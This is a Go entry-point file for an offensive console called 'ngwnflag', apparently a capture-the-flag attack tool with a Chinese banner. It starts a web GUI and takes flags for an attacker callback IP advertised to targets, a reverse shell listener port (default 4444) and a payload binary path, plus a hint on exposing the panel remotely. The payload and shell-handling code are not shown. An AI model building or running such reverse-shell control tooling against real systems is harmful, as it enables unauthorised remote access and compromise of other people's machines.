package main

import (
	"flag"
	"fmt"
	"log"
	"net"
	"net/http"
	"os"
	"time"

	"ngwnflag/internal/console"
)

func main() {
	addr := flag.String("addr", "127.0.0.1:8080", "GUI listen address")
	lhost := flag.String("lhost", "", "attacker callback IP advertised to targets (default: auto-detect)")
	lport := flag.Int("lport", 4444, "default reverse shell listener port")
	payload := flag.String("payload", "", "path to ngwnflag payload binary (default: next to executable or ./dist/ngwnflag)")
	flag.Parse()

	if *lhost == "" {
		*lhost = console.DefaultLHOST()
	}
	if *lport < 1 || *lport > 65535 {
		log.Fatalf("invalid lport: %d", *lport)
	}

	payloadPath := console.FindPayload(*payload)
	if _, err := os.Stat(payloadPath); err != nil {
		log.Printf("[!] payload not found at %s (will show as unavailable until built/copied)", payloadPath)
	}

	ln, err := net.Listen("tcp", *addr)
	if err != nil {
		log.Fatalf("listen %s: %v", *addr, err)
	}
	guiPort := ln.Addr().(*net.TCPAddr).Port

	srv := console.NewServer(console.Config{LHOST: *lhost, LPORT: *lport}, payloadPath, guiPort)
	httpSrv := &http.Server{
		Handler:           srv.Router(),
		ReadHeaderTimeout: 10 * time.Second,
	}

	fmt.Printf("[*] 你管我怎么拿的flag 控制台启动\n")
	fmt.Printf("    GUI     : http://%s\n", ln.Addr().String())
	fmt.Printf("    LHOST   : %s\n", *lhost)
	fmt.Printf("    LPORT   : %d\n", *lport)
	fmt.Printf("    payload : %s\n", payloadPath)
	fmt.Printf("    提示：默认只监听 127.0.0.1；需要远程访问面板时加 --addr 0.0.0.0:8080\n")
	if err := httpSrv.Serve(ln); err != nil && err != http.ErrServerClosed {
		log.Fatalf("serve: %v", err)
	}
}
